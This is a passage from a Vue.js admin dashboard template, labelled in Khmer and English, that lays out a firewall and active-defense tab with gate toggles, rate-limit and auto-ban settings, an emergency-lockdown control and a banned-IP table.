            <!-- Audit Pagination Controls -->
            <div v-if="auditPagination.total > auditPagination.per_page" class="card flex flex-wrap items-center justify-between gap-3 p-4">
                <span class="text-xs text-slate-500">
                    Showing page {{ auditPagination.current_page }} of {{ auditPagination.last_page }} ({{ auditPagination.total }} total entries)
                </span>
                <div class="flex items-center gap-1.5">
                    <button
                        type="button"
                        class="btn btn-secondary btn-sm"
                        :disabled="auditPagination.current_page <= 1"
                        @click="auditPagination.current_page--; fetchAuditLogs()"
                    >
                        Previous
                    </button>
                    <button
                        type="button"
                        class="btn btn-secondary btn-sm"
                        :disabled="auditPagination.current_page >= auditPagination.last_page"
                        @click="auditPagination.current_page++; fetchAuditLogs()"
                    >
                        Next
                    </button>
                </div>
            </div>
        </div>

        <!-- ───────────────────────────────────────────────────────────────────
             TAB 6: FIREWALL & ACTIVE DEFENSE (ទប់ទល់ការវាយប្រហារ)
        ─────────────────────────────────────────────────────────────────── -->
        <div v-if="activeTab === 'defense'" class="space-y-6">
            <!-- Hero Defense Overview Card -->
            <div class="rounded-3xl border border-emerald-500/30 bg-gradient-to-br from-emerald-950/20 via-slate-900/40 to-slate-950/70 p-5.5 backdrop-blur-md shadow-xl dark:border-emerald-500/25">
                <div class="flex flex-wrap items-center justify-between gap-4">
                    <div class="flex items-start gap-3.5">
                        <span class="flex h-12 w-12 shrink-0 items-center justify-center rounded-2xl bg-gradient-to-br from-emerald-600 to-teal-600 text-white shadow-lg shadow-emerald-600/30">
                            <ShieldCheck class="h-6 w-6" />
                        </span>
                        <div>
                            <div class="flex items-center gap-2.5 flex-wrap">
                                <h3 class="text-base sm:text-lg font-black text-slate-900 dark:text-white">
                                    កំពែងការពារ & យន្តការទប់ទល់ការវាយប្រហារ (Active Firewall & Defense Matrix)
                                </h3>
                                <span
                                    v-if="defenseConfig.emergency_lockdown"
                                    class="badge badge-rose text-[10px] font-bold tracking-wider uppercase animate-pulse"
                                >
                                    🚨 DEFCON 1 LOCKDOWN ACTIVE
                                </span>
                                <span
                                    v-else
                                    class="rounded-full bg-emerald-500/10 text-emerald-600 px-2.5 py-0.5 text-[11px] font-bold border border-emerald-500/30 dark:text-emerald-400"
                                >
                                    🛡️ 8-GATE DEFENSE ONLINE
                                </span>
                            </div>
                            <p class="mt-1 text-xs text-slate-500 dark:text-slate-300 max-w-2xl leading-relaxed">
                                យន្តការទប់ទល់ការវាយប្រហារស្វ័យប្រវត្តិកម្រិត Enterprise ដោយប្រើប្រាស់គោលការណ៍ <strong class="text-slate-900 dark:text-white">Defense-in-Depth ចំនួន 8 ដំណាក់កាល</strong>៖ ស្ទាក់កម្ទេច Exploit Payloads, ចាប់ចងនិងបិទ IP Attacker ចូលគុកភ្លាមៗ (Auto-Jail), ទប់ស្កាត់ Brute Force & Rate Limit, សម្អាតមេរោគ Null Bytes, និងចាក់សោរគ្រាអាសន្ន (Emergency Lockdown)។
                            </p>
                        </div>
                    </div>

                    <div class="flex items-center gap-2 flex-wrap">
                        <button
                            type="button"
                            class="btn btn-sm bg-gradient-to-r from-emerald-600 to-teal-600 hover:from-emerald-500 hover:to-teal-500 text-white border-none shadow-md shadow-emerald-600/20 font-bold"
                            @click="showBanIpModal = true"
                        >
                            <Ban class="h-3.5 w-3.5" />
                            + Ban IP ដោយផ្ទាល់ (Manual Jail)
                        </button>
                        <button
                            type="button"
                            class="btn btn-secondary btn-sm"
                            :disabled="simulateRunning"
                            @click="testDefenseInterception"
                        >
                            <Play class="h-3.5 w-3.5 fill-current text-rose-500" />
                            តេស្តការទប់ស្កាត់ (Simulate Exploit)
                        </button>
                        <button
                            type="button"
                            class="btn btn-secondary btn-sm"
                            :disabled="defenseLoading"
                            @click="fetchDefenseData"
                        >
                            <RefreshCw class="h-3.5 w-3.5" :class="{ 'animate-spin': defenseLoading }" />
                            Refresh
                        </button>
                    </div>
                </div>
            </div>

            <!-- Emergency Lockdown Warning Banner -->
            <div
                v-if="defenseConfig.emergency_lockdown"
                class="rounded-2xl border-2 border-rose-500 bg-rose-500/10 p-4.5 text-rose-800 dark:text-rose-200 shadow-lg shadow-rose-500/10 animate-pulse"
            >
                <div class="flex flex-wrap items-center justify-between gap-3">
                    <div class="flex items-center gap-3">
                        <AlertTriangle class="h-6 w-6 shrink-0 text-rose-600 dark:text-rose-400" />
                        <div>
                            <h4 class="font-bold text-sm text-rose-900 dark:text-rose-100">
                                🚨 DEFCON 1 EMERGENCY LOCKDOWN កំពុងដំណើរការ!
                            </h4>
                            <p class="text-xs text-rose-700 dark:text-rose-300 mt-0.5 leading-relaxed">
                                ប្រព័ន្ធត្រូវបានកាត់ផ្តាច់ និងចាក់សោរជាបន្ទាន់។ សំណើទាំងអស់ពី Student, Leader, និង Admin ត្រូវបានបដិសេធ (HTTP 503)។ មានតែ Developer Super Admin ប៉ុណ្ណោះដែលអាចចូលដំណើរការបាន។
                            </p>
                        </div>
                    </div>
                    <button
                        type="button"
                        class="btn btn-sm btn-danger font-bold uppercase tracking-wider"
                        @click="toggleLockdown"
                    >
                        បញ្ឈប់ការចាក់សោរ (Disable Lockdown)
                    </button>
                </div>
            </div>

            <!-- Metric Stat Cards -->
            <div class="grid gap-4 sm:grid-cols-2 lg:grid-cols-4">
                <div class="card p-4 border-rose-500/30 bg-rose-500/5 dark:bg-rose-950/20">
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-semibold text-rose-600 dark:text-rose-400">Jailed Attacker IPs</span>
                        <span class="icon-chip bg-rose-100 text-rose-700 dark:bg-rose-500/20 dark:text-rose-300">
                            <Ban class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2 text-2xl font-black text-rose-600 dark:text-rose-400">{{ defenseStats.total_active_bans || 0 }}</p>
                    <p class="mt-0.5 text-[11px] text-slate-500 dark:text-slate-400">Blocked at Gate 2 (HTTP 403 Jail)</p>
                </div>

                <div class="card p-4 border-amber-500/30 bg-amber-500/5 dark:bg-amber-950/20">
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-semibold text-amber-600 dark:text-amber-400">Threats Intercepted (24h)</span>
                        <span class="icon-chip bg-amber-100 text-amber-700 dark:bg-amber-500/20 dark:text-amber-300">
                            <Flame class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2 text-2xl font-black text-amber-600 dark:text-amber-400">{{ defenseStats.attacks_24h || 0 }}</p>
                    <p class="mt-0.5 text-[11px] text-slate-500 dark:text-slate-400">Exploits halted in last 24 hours</p>
                </div>

                <div class="card p-4 border-emerald-500/30 bg-emerald-500/5 dark:bg-emerald-950/20">
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-semibold text-emerald-600 dark:text-emerald-400">Total Attacks Intercepted</span>
                        <span class="icon-chip bg-emerald-100 text-emerald-700 dark:bg-emerald-500/20 dark:text-emerald-300">
                            <ShieldCheck class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2 text-2xl font-black text-emerald-600 dark:text-emerald-400">{{ defenseStats.total_attacks_detected || 0 }}</p>
                    <p class="mt-0.5 text-[11px] text-slate-500 dark:text-slate-400">100% neutralized with zero data breach</p>
                </div>

                <div class="card p-4">
                    <div class="flex items-center justify-between">
                        <span class="text-xs font-semibold text-slate-500 dark:text-slate-400">Active Defense Posture</span>
                        <span class="icon-chip bg-slate-100 text-slate-600 dark:bg-white/10 dark:text-slate-300">
                            <Sliders class="h-4 w-4" />
                        </span>
                    </div>
                    <p class="mt-2 text-lg font-black text-emerald-600 dark:text-emerald-400 flex items-center gap-1.5">
                        <span class="h-2 w-2 rounded-full bg-emerald-500 animate-ping"></span>
                        8 / 8 GATES ONLINE
                    </p>
                    <p class="mt-0.5 text-[11px] text-slate-400">Defense-in-Depth Pipeline Active</p>
                </div>
            </div>

            <!-- Active Defense Configuration Matrix (The 6 Gates) -->
            <div class="card p-5 space-y-4">
                <div class="flex flex-wrap items-center justify-between gap-3 border-b border-slate-100 pb-3 dark:border-white/5">
                    <div>
                        <h4 class="font-bold text-slate-900 dark:text-white flex items-center gap-2">
                            <Sliders class="h-4 w-4 text-emerald-500" />
                            ការកំណត់កំពែងការពារ & គោលនយោបាយទប់ទល់ (Active Defense Policy Matrix)
                        </h4>
                        <p class="text-xs text-slate-500 dark:text-slate-400 mt-0.5">
                            កែសម្រួល ឬបិទ/បើកស្រទាប់ការពារនីមួយៗតាមតម្រូវការជាក់ស្ដែងរបស់ Developer Super Admin
                        </p>
                    </div>
                    <button
                        type="button"
                        class="btn btn-sm btn-primary bg-emerald-600 hover:bg-emerald-500 border-none text-white font-bold"
                        :disabled="defenseSaving"
                        @click="saveDefenseConfig"
                    >
                        <ShieldCheck class="h-3.5 w-3.5" />
                        {{ defenseSaving ? 'Saving…' : 'រក្សាទុកការកំណត់កំពែង (Save Firewall Config)' }}
                    </button>
                </div>

                <div class="grid gap-4 md:grid-cols-2 lg:grid-cols-3 text-xs">
                    <!-- Gate 1: Exploit Shield -->
                    <div class="rounded-2xl border p-4 transition" :class="defenseConfig.shield_enabled ? 'border-emerald-500/30 bg-emerald-500/5 dark:bg-emerald-950/20' : 'border-slate-200 dark:border-white/10 opacity-70'">
                        <div class="flex items-center justify-between">
                            <div class="flex items-center gap-2">
                                <span class="flex h-8 w-8 items-center justify-center rounded-lg bg-emerald-100 text-emerald-700 dark:bg-emerald-500/20 dark:text-emerald-300">
                                    <ShieldAlert class="h-4 w-4" />
                                </span>
                                <div>
                                    <p class="font-bold text-slate-900 dark:text-white">Gate 1: Exploit Shield</p>
                                    <span class="text-[10px] text-slate-400 font-mono">Payload Auto-Dropper</span>
                                </div>
                            </div>
                            <label class="relative inline-flex items-center cursor-pointer">
                                <input v-model="defenseConfig.shield_enabled" type="checkbox" class="sr-only peer" />
                                <div class="w-9 h-5 bg-slate-300 peer-focus:outline-none rounded-full peer peer-checked:after:translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:left-[2px] after:bg-white after:border-slate-300 after:border after:rounded-full after:h-4 after:w-4 after:transition-all peer-checked:bg-emerald-600 dark:bg-slate-700"></div>
                            </label>
                        </div>
                        <p class="mt-2.5 text-slate-600 dark:text-slate-300 leading-relaxed text-[11px]">
                            ស្ទាក់កម្ទេចចោលភ្លាមៗ (Drop with 403 Forbidden) នូវរាល់ Request ដែលមានបង្កប់ SQL Injection, XSS, Path Traversal, ឬ RCE មុនពេលវាប៉ះពាល់ដល់ Controller ឬ Database។
                        </p>
                        <div class="mt-3 flex items-center justify-between pt-2 border-t border-slate-200/60 dark:border-white/5">
                            <span class="text-[10px] text-slate-400">Response Mode:</span>
                            <span class="badge text-[9px] font-bold" :class="defenseConfig.shield_enabled ? 'badge-emerald' : 'badge-slate'">
                                {{ defenseConfig.shield_enabled ? 'HTTP 403 FORBIDDEN DROP' : 'BYPASSED' }}
                            </span>
                        </div>
                    </div>

                    <!-- Gate 2: Attacker Auto-Jail -->
                    <div class="rounded-2xl border p-4 transition" :class="defenseConfig.auto_ban_enabled ? 'border-rose-500/30 bg-rose-500/5 dark:bg-rose-950/20' : 'border-slate-200 dark:border-white/10 opacity-70'">
                        <div class="flex items-center justify-between">
                            <div class="flex items-center gap-2">
                                <span class="flex h-8 w-8 items-center justify-center rounded-lg bg-rose-100 text-rose-700 dark:bg-rose-500/20 dark:text-rose-300">
                                    <Ban class="h-4 w-4" />
                                </span>
                                <div>
                                    <p class="font-bold text-slate-900 dark:text-white">Gate 2: Attacker Auto-Jail</p>
                                    <span class="text-[10px] text-slate-400 font-mono">Automated IP Ban</span>
                                </div>
                            </div>
                            <label class="relative inline-flex items-center cursor-pointer">
                                <input v-model="defenseConfig.auto_ban_enabled" type="checkbox" class="sr-only peer" />
                                <div class="w-9 h-5 bg-slate-300 peer-focus:outline-none rounded-full peer peer-checked:after:translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:left-[2px] after:bg-white after:border-slate-300 after:border after:rounded-full after:h-4 after:w-4 after:transition-all peer-checked:bg-rose-600 dark:bg-slate-700"></div>
                            </label>
                        </div>
                        <p class="mt-2.5 text-slate-600 dark:text-slate-300 leading-relaxed text-[11px]">
                            តាមដាន Threat Strikes លើ IP Attacker ហើយចាក់សោរ/ហាមឃាត់ IP នោះភ្លាមៗ (Auto-Jail) កាលណាឈានដល់ដែនកំណត់ (Critical Exploit = 2 Strikes ជាប់គុកភ្លាមៗ)។
                        </p>
                        <div class="mt-3 grid grid-cols-2 gap-2 pt-2 border-t border-slate-200/60 dark:border-white/5">
                            <div>
                                <label class="text-[10px] text-slate-400 block font-medium">Strikes ជាប់គុក:</label>
                                <input
                                    v-model.number="defenseConfig.auto_ban_threshold"
                                    type="number"
                                    min="1"
                                    max="10"
                                    class="input py-1 text-xs font-mono font-bold mt-1"
                                />
                            </div>
                            <div>
                                <label class="text-[10px] text-slate-400 block font-medium">ថិរវេលាឃាត់ (ម៉ោង):</label>
                                <input
                                    v-model.number="defenseConfig.auto_ban_hours"
                                    type="number"
                                    min="0"
                                    max="8760"
                                    class="input py-1 text-xs font-mono font-bold mt-1"
                                    placeholder="0 = Permanent"
                                />
                            </div>
                        </div>
                    </div>

                    <!-- Gate 3: Rate Limiter -->
                    <div class="rounded-2xl border p-4 transition" :class="defenseConfig.rate_limit_enabled ? 'border-amber-500/30 bg-amber-500/5 dark:bg-amber-950/20' : 'border-slate-200 dark:border-white/10 opacity-70'">
                        <div class="flex items-center justify-between">
                            <div class="flex items-center gap-2">
                                <span class="flex h-8 w-8 items-center justify-center rounded-lg bg-amber-100 text-amber-700 dark:bg-amber-500/20 dark:text-amber-300">
                                    <Activity class="h-4 w-4" />
                                </span>
                                <div>
                                    <p class="font-bold text-slate-900 dark:text-white">Gate 3: Rate Limiting</p>
                                    <span class="text-[10px] text-slate-400 font-mono">Anti-Brute-Force & DoS</span>
                                </div>
                            </div>
                            <label class="relative inline-flex items-center cursor-pointer">
                                <input v-model="defenseConfig.rate_limit_enabled" type="checkbox" class="sr-only peer" />
                                <div class="w-9 h-5 bg-slate-300 peer-focus:outline-none rounded-full peer peer-checked:after:translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:left-[2px] after:bg-white after:border-slate-300 after:border after:rounded-full after:h-4 after:w-4 after:transition-all peer-checked:bg-amber-600 dark:bg-slate-700"></div>
                            </label>
                        </div>
                        <p class="mt-2.5 text-slate-600 dark:text-slate-300 leading-relaxed text-[11px]">
                            ទប់ស្កាត់ការបាញ់សំណើហួសហេតុក្នុងមួយនាទី (RPM) ដើម្បីការពារ API Server ពី DoS Attack, Credential Stuffing, និងការទាយពាក្យសម្ងាត់ (HTTP 429 Too Many Requests)។
                        </p>
                        <div class="mt-3 flex items-center justify-between pt-2 border-t border-slate-200/60 dark:border-white/5">
                            <label class="text-[10px] text-slate-400 block font-medium">Max Requests / Min:</label>
                            <input
                                v-model.number="defenseConfig.rate_limit_rpm"
                                type="number"
                                min="10"
                                max="2000"
                                class="input py-1 text-xs font-mono font-bold w-24 text-right"
                            />
                        </div>
                    </div>

                    <!-- Gate 4: Input Sanitizer -->
                    <div class="rounded-2xl border p-4 transition" :class="defenseConfig.input_sanitization_enabled ? 'border-sky-500/30 bg-sky-500/5 dark:bg-sky-950/20' : 'border-slate-200 dark:border-white/10 opacity-70'">
                        <div class="flex items-center justify-between">
                            <div class="flex items-center gap-2">
                                <span class="flex h-8 w-8 items-center justify-center rounded-lg bg-sky-100 text-sky-700 dark:bg-sky-500/20 dark:text-sky-300">
                                    <Code2 class="h-4 w-4" />
                                </span>
                                <div>
                                    <p class="font-bold text-slate-900 dark:text-white">Gate 4: Input Sanitizer</p>
                                    <span class="text-[10px] text-slate-400 font-mono">Null-Byte & Binary Scrub</span>
                                </div>
                            </div>
                            <label class="relative inline-flex items-center cursor-pointer">
                                <input v-model="defenseConfig.input_sanitization_enabled" type="checkbox" class="sr-only peer" />
                                <div class="w-9 h-5 bg-slate-300 peer-focus:outline-none rounded-full peer peer-checked:after:translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:left-[2px] after:bg-white after:border-slate-300 after:border after:rounded-full after:h-4 after:w-4 after:transition-all peer-checked:bg-sky-600 dark:bg-slate-700"></div>
                            </label>
                        </div>
                        <p class="mt-2.5 text-slate-600 dark:text-slate-300 leading-relaxed text-[11px]">
                            សម្អាត និងដកចេញដោយស្វ័យប្រវត្តិនូវ Null Bytes (<code class="bg-slate-200 dark:bg-white/10 px-1 py-0.5 rounded font-mono">%00</code>, <code class="bg-slate-200 dark:bg-white/10 px-1 py-0.5 rounded font-mono">\x00</code>) និងកូដ Binary Control codes ពីគ្រប់ Request Parameters មុនពេលវាត្រូវបានដំណើរការ។
                        </p>
                        <div class="mt-3 flex items-center justify-between pt-2 border-t border-slate-200/60 dark:border-white/5">
                            <span class="text-[10px] text-slate-400">Scrubbing Scope:</span>
                            <span class="badge badge-sky text-[9px] font-bold">Query, Body & Headers</span>
                        </div>
                    </div>

                    <!-- Gate 5: Security Response Headers -->
                    <div class="rounded-2xl border p-4 transition" :class="defenseConfig.security_headers_enabled ? 'border-purple-500/30 bg-purple-500/5 dark:bg-purple-950/20' : 'border-slate-200 dark:border-white/10 opacity-70'">
                        <div class="flex items-center justify-between">
                            <div class="flex items-center gap-2">
                                <span class="flex h-8 w-8 items-center justify-center rounded-lg bg-purple-100 text-purple-700 dark:bg-purple-500/20 dark:text-purple-300">
                                    <ShieldCheck class="h-4 w-4" />
                                </span>
                                <div>
                                    <p class="font-bold text-slate-900 dark:text-white">Gate 5: Security Headers</p>
                                    <span class="text-[10px] text-slate-400 font-mono">Anti-Clickjacking & Sniffing</span>
                                </div>
                            </div>
                            <label class="relative inline-flex items-center cursor-pointer">
                                <input v-model="defenseConfig.security_headers_enabled" type="checkbox" class="sr-only peer" />
                                <div class="w-9 h-5 bg-slate-300 peer-focus:outline-none rounded-full peer peer-checked:after:translate-x-full peer-checked:after:border-white after:content-[''] after:absolute after:top-[2px] after:left-[2px] after:bg-white after:border-slate-300 after:border after:rounded-full after:h-4 after:w-4 after:transition-all peer-checked:bg-purple-600 dark:bg-slate-700"></div>
                            </label>
                        </div>
                        <p class="mt-2.5 text-slate-600 dark:text-slate-300 leading-relaxed text-[11px]">
                            បំពាក់ក្បាលការពារសុវត្ថិភាពលើគ្រប់ HTTP Responses (X-Frame-Options: DENY, X-Content-Type-Options: nosniff, Referrer-Policy, Permissions-Policy) ការពារ Browser Attacks។
                        </p>
                        <div class="mt-3 flex items-center justify-between pt-2 border-t border-slate-200/60 dark:border-white/5">
                            <span class="text-[10px] text-slate-400">Enforcement:</span>
                            <span class="badge badge-purple text-[9px] font-bold">Strict Modern Standards</span>
                        </div>
                    </div>

                    <!-- Gate 6: Emergency Lockdown -->
                    <div class="rounded-2xl border p-4 transition" :class="defenseConfig.emergency_lockdown ? 'border-rose-600 bg-rose-600/10 dark:bg-rose-950/40' : 'border-slate-200 dark:border-white/10'">
                        <div class="flex items-center justify-between">
                            <div class="flex items-center gap-2">
                                <span class="flex h-8 w-8 items-center justify-center rounded-lg bg-rose-100 text-rose-700 dark:bg-rose-500/20 dark:text-rose-300">
                                    <AlertTriangle class="h-4 w-4" />
                                </span>
                                <div>
                                    <p class="font-bold text-slate-900 dark:text-white">Gate 6: DEFCON 1 Lockdown</p>
                                    <span class="text-[10px] text-slate-400 font-mono">Emergency Kill-Gate</span>
                                </div>
                            </div>
                            <span class="badge text-[9px] font-bold" :class="defenseConfig.emergency_lockdown ? 'badge-rose animate-pulse' : 'badge-slate'">
                                {{ defenseConfig.emergency_lockdown ? 'LOCKDOWN ACTIVE' : 'STANDBY' }}
                            </span>
                        </div>
                        <p class="mt-2.5 text-slate-600 dark:text-slate-300 leading-relaxed text-[11px]">
                            បិទច្រកទ្វារ API ទាំងអស់ភ្លាមៗ (ឆ្លើយតប HTTP 503) ក្នុងករណីមានការវាយប្រហារធ្ងន់ធ្ងរ។ <strong>មានតែ Super Admin ប៉ុណ្ណោះដែលអាចបញ្ជាបាន</strong> ដើម្បីជួសជុល និងស្តារប្រព័ន្ធឡើងវិញ។
                        </p>
                        <div class="mt-3 flex items-center justify-end pt-2 border-t border-slate-200/60 dark:border-white/5">
                            <button
                                type="button"
                                class="btn btn-xs font-bold"
                                :class="defenseConfig.emergency_lockdown ? 'btn-danger' : 'btn-secondary text-rose-600 dark:text-rose-400'"
                                @click="toggleLockdown"
                            >
                                {{ defenseConfig.emergency_lockdown ? '🛑 បិទ Lockdown ឥឡូវនេះ' : '⚠️ ចាក់សោរគ្រាអាសន្ន (Lockdown)' }}
                            </button>
                        </div>
                    </div>
                </div>
            </div>

            <!-- Attacker IP Jail & Blacklist Management Table -->
            <div class="card overflow-hidden">
                <div class="p-4 border-b border-slate-100 dark:border-white/5 bg-slate-50/50 dark:bg-white/[0.02]">
                    <div class="flex flex-wrap items-center justify-between gap-3">
                        <div>
                            <h4 class="font-bold text-slate-900 dark:text-white flex items-center gap-2">
                                <Ban class="h-4 w-4 text-rose-500" />
                                បញ្ជីឈ្មោះ IP ដែលត្រូវបានចាប់ចង/ហាមឃាត់ (Attacker IP Jail & Blacklist)
                            </h4>
                            <p class="text-xs text-slate-500 dark:text-slate-400 mt-0.5">
                                រាល់ IP ក្នុងតារាងនេះត្រូវបានបដិសេធចោលភ្លាមៗត្រឹម Gate 2 (Drop with HTTP 403) មុនពេលឈានដល់ប្រព័ន្ធខាងក្នុង
                            </p>
                        </div>

                        <div class="flex items-center gap-2 flex-wrap">
                            <div class="relative">
                                <Search class="absolute left-3 top-1/2 -translate-y-1/2 h-3.5 w-3.5 text-slate-400" />
                                <input
                                    v-model="bannedIpSearch"
                                    type="text"
                                    class="input pl-8 py-1.5 text-xs w-48 sm:w-60"
                                    placeholder="ស្វែងរក IP Address, មូលហេតុ…"
                                />
                            </div>
                            <div class="flex items-center rounded-lg bg-slate-100 p-0.5 text-xs dark:bg-white/10">
                                <button
                                    type="button"
                                    class="rounded-md px-2.5 py-1 text-[11px] font-semibold transition"
                                    :class="bannedIpFilter === 'all' ? 'bg-white text-slate-900 shadow-sm dark:bg-surface-dark dark:text-white' : 'text-slate-500'"
                                    @click="bannedIpFilter = 'all'"
                                >
                                    ទាំងអស់ ({{ bannedIps.length }})
                                </button>
                                <button
                                    type="button"
                                    class="rounded-md px-2.5 py-1 text-[11px] font-semibold transition"
                                    :class="bannedIpFilter === 'active' ? 'bg-white text-slate-900 shadow-sm dark:bg-surface-dark dark:text-white' : 'text-slate-500'"
                                    @click="bannedIpFilter = 'active'"
                                >
                                    កំពុងជាប់គុក ({{ bannedIps.filter(b => b.is_active).length }})
                                </button>
                                <button
                                    type="button"
                                    class="rounded-md px-2.5 py-1 text-[11px] font-semibold transition"
                                    :class="bannedIpFilter === 'inactive' ? 'bg-white text-slate-900 shadow-sm dark:bg-surface-dark dark:text-white' : 'text-slate-500'"
                                    @click="bannedIpFilter = 'inactive'"
                                >
                                    បានដោះលែង ({{ bannedIps.filter(b => !b.is_active).length }})
                                </button>
                            </div>
                        </div>
                    </div>
                </div>

                <div class="overflow-x-auto rounded-xl border border-slate-200/80 dark:border-white/10">
                    <table class="table table-compact">
                        <thead>
                            <tr>
                                <th>Attacker IP & Origin</th>
                                <th>Attack Type Detected</th>
                                <th>Threat Strikes</th>
                                <th>Reason & Trigger Context</th>
                                <th>Enforced By</th>
                                <th>Term / Expiration</th>
                                <th class="text-right">Actions</th>
                            </tr>
                        </thead>
                        <tbody>
                            <tr v-if="filteredBannedIps.length === 0">
                                <td colspan="7" class="p-8 text-center text-slate-400">
                                    <div class="flex flex-col items-center justify-center gap-2">
                                        <CheckCircle2 class="h-8 w-8 text-emerald-500" />
                                        <p class="font-semibold text-slate-600 dark:text-slate-300">មិនមាន IP ជាប់គុកត្រូវនឹងការស្វែងរកឡើយ (No Banned IPs)</p>
                                        <p class="text-[11px] text-slate-400">ប្រព័ន្ធមានសុវត្ថិភាពខ្ពស់ គ្មាន Attacker ណាទម្លុះកំពែងការពារបានឡើយ</p>
                                    </div>
                                </td>
                            </tr>
                            <tr
                                v-for="ban in filteredBannedIps"
                                :key="ban.id"
                                :class="{ 'opacity-60 bg-slate-50/30': !ban.is_active }"
                            >
                                <td class="font-mono">
                                    <div class="flex items-center gap-2">
                                        <span class="flex h-6 w-6 shrink-0 items-center justify-center rounded-full" :class="ban.is_active ? 'bg-rose-100 text-rose-600 dark:bg-rose-500/20 dark:text-rose-400' : 'bg-slate-100 text-slate-400'">
                                            <Ban class="h-3 w-3" />
                                        </span>
                                        <div>
                                            <div class="flex items-center gap-1.5">
                                                <strong class="font-bold text-slate-900 dark:text-white">{{ ban.ip_address }}</strong>
                                                <button
                                                    type="button"
                                                    class="text-slate-400 hover:text-slate-600 dark:hover:text-slate-200"
                                                    title="Copy IP"
                                                    @click="copyToClipboard(ban.ip_address)"
                                                >
                                                    <Copy class="h-3 w-3" />
                                                </button>
                                            </div>
                                            <span class="text-[10px] text-slate-400 font-sans block">External Attacker</span>
                                        </div>
                                    </div>
                                </td>

                                <td>
                                    <span class="badge border font-mono text-[10px] font-bold" :class="getAttackBadgeClass(ban.attack_type)">
                                        {{ ban.attack_type || 'MANUAL_BAN' }}
                                    </span>
                                </td>

                                <td class="font-mono">
                                    <span class="badge badge-rose text-[10px] font-bold">
                                        {{ ban.strike_count || 1 }} STRIKES
                                    </span>
                                </td>

                                <td class="max-w-xs">
                                    <p class="truncate font-medium text-slate-700 dark:text-slate-200" :title="ban.reason">
                                        {{ ban.reason }}
                                    </p>
                                    <span class="text-[10px] text-slate-400">Jailed at: {{ formatDateTime(ban.created_at) }}</span>
                                </td>

                                <td>
                                    <span class="badge badge-slate text-[10px]">
                                        {{ ban.banned_by || 'Security Shield' }}
                                    </span>
                                </td>

                                <td class="font-mono text-xs">
                                    <div v-if="ban.is_active">
                                        <span v-if="!ban.banned_until" class="badge badge-rose text-[10px] font-bold">
                                            Permanent Ban
                                        </span>
                                        <span v-else class="text-amber-600 dark:text-amber-400 font-semibold block text-[11px]">
                                            Until {{ formatDateTime(ban.banned_until) }}
                                        </span>
                                    </div>
                                    <div v-else>
                                        <span class="badge badge-emerald text-[10px] font-bold">
                                            Pardoned / Lifted
                                        </span>
                                    </div>
                                </td>

                                <td class="text-right">
                                    <button
                                        v-if="ban.is_active"
                                        type="button"
                                        class="btn btn-xs bg-emerald-600 hover:bg-emerald-500 text-white border-none font-bold shadow-sm"
                                        @click="handleUnbanIp(ban.ip_address)"
                                    >
                                        <CheckCircle2 class="h-3 w-3" />
                                        ដោះលែង (Unban IP)
                                    </button>
                                    <button
                                        v-else
                                        type="button"
                                        class="btn btn-xs btn-secondary"
                                        @click="rebanIp(ban)"
                                    >
                                        <Ban class="h-3 w-3 text-rose-500" />
                                        Ban ឡើងវិញ
                                    </button>
                                </td>
                            </tr>
                        </tbody>
                    </table>
                </div>
            </div>

            <!-- Architectural Blueprint: 8 Layers of Defense-in-Depth -->
            <div class="card p-5 space-y-4">
                <div class="border-b border-slate-100 pb-3 dark:border-white/5">
                    <h4 class="font-bold text-slate-900 dark:text-white flex items-center gap-2">
                        <Shield class="h-4 w-4 text-brand-500" />
                        ផែនទីស្ថាបត្យកម្មប្រព័ន្ធទប់ទល់ការវាយប្រហារ (8-Layer Defense-in-Depth Architecture)
                    </h4>
                    <p class="text-xs text-slate-500 dark:text-slate-400 mt-0.5">
                        ដំណើរការនៃរាល់ Request ដែលហោះចូលមកប្រព័ន្ធ ឆ្លងកាត់ច្រកទ្វារសុវត្ថិភាពទាំង 8 តាមលំដាប់លំដោយ
                    </p>
                </div>

                <div class="grid gap-3 sm:grid-cols-2 lg:grid-cols-4 text-xs font-mono">
                    <div class="rounded-xl border border-rose-500/20 bg-rose-500/5 p-3.5 space-y-1.5 dark:border-rose-500/10">
                        <div class="flex items-center justify-between">
                            <span class="rounded bg-rose-600 text-white px-1.5 py-0.5 text-[9px] font-bold">GATE 1</span>
                            <span class="text-[10px] text-rose-600 font-bold">HTTP 503</span>
                        </div>
                        <h5 class="font-bold text-slate-900 dark:text-white font-sans text-xs">Emergency Lockdown Check</h5>
                        <p class="text-[11px] text-slate-500 dark:text-slate-400 font-sans leading-normal">
                            ប្រសិនបើប្រព័ន្ធបើក DEFCON Lockdown រាល់ Request មិនមែនជា Super Admin ត្រូវបញ្ឈប់ភ្លាមៗ។
                        </p>
                    </div>

                    <div class="rounded-xl border border-rose-500/20 bg-rose-500/5 p-3.5 space-y-1.5 dark:border-rose-500/10">
                        <div class="flex items-center justify-between">
                            <span class="rounded bg-rose-600 text-white px-1.5 py-0.5 text-[9px] font-bold">GATE 2</span>
                            <span class="text-[10px] text-rose-600 font-bold">HTTP 403</span>
                        </div>
                        <h5 class="font-bold text-slate-900 dark:text-white font-sans text-xs">IP Jail / Blacklist Drop</h5>
                        <p class="text-[11px] text-slate-500 dark:text-slate-400 font-sans leading-normal">
                            ទម្លាក់ចោល IP ដែលជាប់ក្នុង Banned List តាមរយៈ Memory Cache ក្នុងល្បឿនក្រោម 1ms។
                        </p>
                    </div>

                    <div class="rounded-xl border border-amber-500/20 bg-amber-500/5 p-3.5 space-y-1.5 dark:border-amber-500/10">
                        <div class="flex items-center justify-between">
                            <span class="rounded bg-amber-600 text-white px-1.5 py-0.5 text-[9px] font-bold">GATE 3</span>
                            <span class="text-[10px] text-amber-600 font-bold">HTTP 429</span>
                        </div>
                        <h5 class="font-bold text-slate-900 dark:text-white font-sans text-xs">Anti-Brute-Force & Rate Limit</h5>
                        <p class="text-[11px] text-slate-500 dark:text-slate-400 font-sans leading-normal">
                            រារាំងការបាញ់សំណើហួសកំណត់ (Flood/DoS/Password Guessing) និងកំណត់ 60s cooldown។
                        </p>
                    </div>

